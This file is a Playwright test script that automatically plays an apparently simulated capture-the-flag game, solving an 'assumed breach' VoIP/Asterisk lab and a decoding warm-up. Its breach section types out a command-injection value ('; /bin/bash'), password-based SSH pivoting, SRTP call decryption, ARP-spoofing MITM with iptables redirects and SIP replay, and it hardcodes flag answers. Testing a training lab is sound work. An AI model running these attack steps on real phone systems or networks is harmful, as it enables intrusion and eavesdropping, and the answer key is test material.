#!/usr/bin/env node
/* Picks the other jobs on the board and solves every flag at the desks they belong to: assumed breach (9) and the warm-up (9).
 *   cd practice && python3 -m http.server 8099 &   then   node den/test-jobs.js [breach|warmup] */
const { chromium } = require('playwright');
const BASE = (process.env.BASE || 'http://127.0.0.1:8099').replace(/\/$/, ''), ONLY = process.argv[2];
const slow = /tcpdump|dtls-mitm|arpspoof|transcribe|^node|^$/;

(async () => {
  const browser = await chromium.launch({ args: ['--no-sandbox', '--use-gl=angle', '--use-angle=swiftshader', '--enable-unsafe-swiftshader'] });
  const page = await browser.newPage({ viewport: { width: 800, height: 480 } }), errors = [];
  page.on('pageerror', e => errors.push(e.message)); page.on('console', m => m.type() === 'error' && errors.push(m.text()));
  const check = (ok, what) => { console.log((ok ? 'ok   ' : 'FAIL ') + what); if (!ok) process.exitCode = 1; };
  await page.goto(BASE + '/den/?q=low'); 
  // The intro: nothing starts until you choose, and the choice decides what the desks are for.
  await page.waitForFunction(() => !document.getElementById('loading'), null, { timeout: 60000 }); check(await page.locator('#picks button').count() === 3 && await page.locator('#intro').isVisible(), 'the intro waits for a choice');
  await page.click('#picks button:has-text("Warm-Up")'); await page.waitForFunction(() => !document.getElementById('intro'), null, { timeout: 20000 }); check(/^01 Warm-up/.test(await page.locator('#stations button').first().textContent()), 'the choice decides what the desks are for');
  const data = await (await page.request.get(BASE + '/lab-data.json')).json(), secret = id => 'submit ' + Buffer.from(data.flags[id].b64, 'base64');
  let lab; const seen = [];
  const pick = async title => {
    await page.waitForSelector('#shell', { state: 'attached', timeout: 30000 }); const old = await page.$eval('#shell', f => f.title);
    await page.keyboard.press('Escape'); await page.waitForTimeout(1200); await page.keyboard.press('t'); await page.waitForFunction(() => document.activeElement.id === 'say', null, { timeout: 20000 });
    await page.keyboard.type('what other jobs are there?'); await page.keyboard.press('Enter'); await page.waitForFunction(() => document.body.dataset.visit === 'board', null, { timeout: 20000 }); await page.waitForTimeout(1200);
    await page.click(`#jobs button:text-is("${title}")`); await page.waitForFunction(o => document.querySelector('#shell') && document.querySelector('#shell').title !== o, old, { timeout: 30000 }); await page.waitForTimeout(1200);
    lab = await (await page.$('#shell')).contentFrame(); check(!await lab.evaluate(() => document.querySelector('#term').textContent), title + ' opens with clean screens');
  };
  const next = () => page.locator('#stations button.next').textContent();
  const sit = async n => { await page.keyboard.press('Escape'); await page.waitForFunction(() => !document.body.classList.contains('seated')); await page.waitForTimeout(1200); check((await next())[1] === String(n), 'the lights lead to ' + await next()); await page.keyboard.press(String(n)); await page.waitForSelector('#shell.on', { timeout: 15000 }); await page.waitForTimeout(200); };
  const type = async lines => { for (const l of lines) { await page.keyboard.type(l); await page.keyboard.press('Enter'); await page.waitForTimeout(slow.test(l) ? 2300 : 250); } };
  const last = () => lab.evaluate(() => [...document.querySelectorAll('#term .line')].map(l => l.textContent).filter(Boolean));
  const read = async cmd => { await type([cmd]); const l = await last(); return l.slice(l.findLastIndex(x => x.endsWith('$ ' + cmd)) + 1).join('\n'); };
  const progress = () => page.evaluate(() => ({ ...JSON.parse(localStorage.ghl_lab_v4 || '{}').solved, ...JSON.parse(localStorage.ghs_state || '{}') }));

  if (ONLY !== 'warmup') {
    await pick('Asterisk PBX: assumed breach');
    const pw = data.breach.loot.voipadmin_secret, over = `sshpass -p '${pw}' ssh voipadmin@10.13.20.9`;
    await sit(1); check((await last()).some(l => /01 Foothold/.test(l)), 'the desk says what it is for');
    await type(['nc 10.13.20.15 7070', 'DIAG 127.0.0.1; /bin/bash', secret('foothold'), 'cat /opt/deploy/provision.sh', secret('discovery')]); await page.waitForTimeout(600); check((await last()).some(l => /lights to 02/.test(l)), 'a finished desk points to the next');
    await sit(2); await type([over, 'cat /etc/motd', secret('lateral'), 'nmap -sU -sV -p 5060 --script sip-methods 10.13.37.10', secret('recon')]);
    await sit(3); await type(['ssh voipadmin@10.13.20.9', 'nc 10.13.37.10 5038', 'Action: Login', 'Username: ' + data.ami.user, 'Secret: ' + data.ami.secret, '', 'exit', secret('cti'), 'ssh ctf@dumper', 'tcpdump -i eth0 -w lab.pcap', 'exit', 'scp ctf@dumper:/var/captures/lab.pcap ~/captures/', 'tshark -r ~/captures/lab.pcap -V -Y "sip||sdp"',
      'srtp-decrypt --pcap ~/captures/lab.pcap --key ' + data.calls.sdes.inline_key + ' --out loot/sdes.pcap', 'rtp-extract loot/sdes.pcap --out loot/stream-0.wav', 'transcribe loot/stream-0.wav', secret('sdes')]);
    await sit(4); await type(['ssh voipadmin@10.13.20.9', 'arpspoof -i eth0 -t 10.13.37.10 10.13.37.121', 'sysctl -w net.ipv4.ip_forward=1', 'iptables -t nat -A PREROUTING -p udp --dport 5060 -j REDIRECT', 'dtls-mitm', secret('dtls'), 'sipexer -mt MESSAGE -mb UNLOCK sip:10.13.37.10', secret('replay')]);
    await sit(5); await type(['nc 10.13.20.15 7070', 'DIAG x; /bin/bash', 'cat /var/log/rsupport.log', 'systemctl stop rsupportd', 'exit', 'ssh voipadmin@10.13.20.9', 'cat /var/log/auth.log', 'passwd voipadmin', 'pbxctl set 701 dtls_verify yes', 'harden']);
    check((await last()).some(l => l.includes('capstone: FLAG{')), 'the last flag appears when the chain is closed'); await type([secret('harden')]);
    const got = await progress(), want = ['foothold', 'discovery', 'lateral', 'recon', 'cti', 'sdes', 'dtls', 'replay', 'harden']; check(want.every(f => got[f]), 'assumed breach, solved: ' + want.filter(f => got[f]).join(', '));
  }

  if (ONLY !== 'breach') { // every flag here is worked out with the tools on the screen, none is read from a file in this test
    if (await page.$eval('#shell', f => f.title).catch(() => '') !== 'Console: GhostHourSec Warm-Up') { if (ONLY) await page.waitForSelector('#shell', { state: 'attached', timeout: 30000 }); else await pick('GhostHourSec Warm-Up'); } lab = await (await page.$('#shell')).contentFrame(); const flag = t => (t.match(/GHS\{[^}]*\}/) || ['submit nothing found in: ' + t])[0], hand = async t => type(['submit ' + flag(t)]);
    await sit(1); await hand(await read("grep GHS plain-sight/page.html")); await hand(await read('cat not-encryption/intercept.txt | base64 -d')); await hand(await read("cat shift-happens/shift.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'"));
    await sit(2); await hand(await read(`node -e "const b=Buffer.from(require('fs').readFileSync('one-byte/dump.hex','utf8'),'hex'); console.log(b.map(x=>x^0x42).toString())"`));
    await hand(await read(`node -e "let i=0; console.log(require('fs').readFileSync('ghost-key/ghost-key.txt','utf8').replace(/[a-z]/gi,c=>{const b=c<'a'?65:97; return String.fromCharCode((c.charCodeAt(0)-b-('GHOST'.charCodeAt(i++%5)-65)+26)%26+b)}))"`));
    await sit(3); await hand(await read('grep DEBUG logs-never-lie/server.log | cut -d = -f 2 | base64 -d')); check(/PNG image data, 144 x 144/.test(await read('file the-picture/ghost.png')), 'the picture is a real PNG'); await hand(await read('strings the-picture/ghost.png | grep GHS'));
    await sit(4); check(await read('node checker/checker.js nope') === 'rejected', 'the checker runs'); await hand(await read(`node -p "[109,98,121,81,64,30,92,30,89,73,88,27,90,94,117,66,27,78,25,89,117,68,26,94,66,27,68,77,87].map(b=>String.fromCharCode(b^42)).join('')"`));
    await sit(5); await read('cat know-your-ghost/notes.txt'); check(/Wrong flag/.test(await read('submit GHS{wrong}')), 'a wrong flag is refused'); await type(['submit GHS{h4rd_dr1v3_h34rt_g0ld_ch41n}']);
    check(/Killed/.test(await (async () => { await page.keyboard.type('node -e "while(1);"'); await page.keyboard.press('Enter'); await page.waitForTimeout(3800); return (await last()).slice(-3).join('\n'); })()), 'a program that never ends is stopped');
    const got = await progress(), want = ['source', 'base64', 'rot13', 'xor', 'vigenere', 'logs', 'metadata', 'jsreverse', 'osint']; check(want.every(f => got[f]), 'warm-up, solved: ' + want.filter(f => got[f]).join(', '));
    if (!want.every(f => got[f])) console.log((await last()).slice(-60).join('\n'));
  }
  check(!errors.length, 'no JavaScript errors ' + errors.join(' | ')); await browser.close();
})().catch(e => { console.error(e); process.exit(1); });
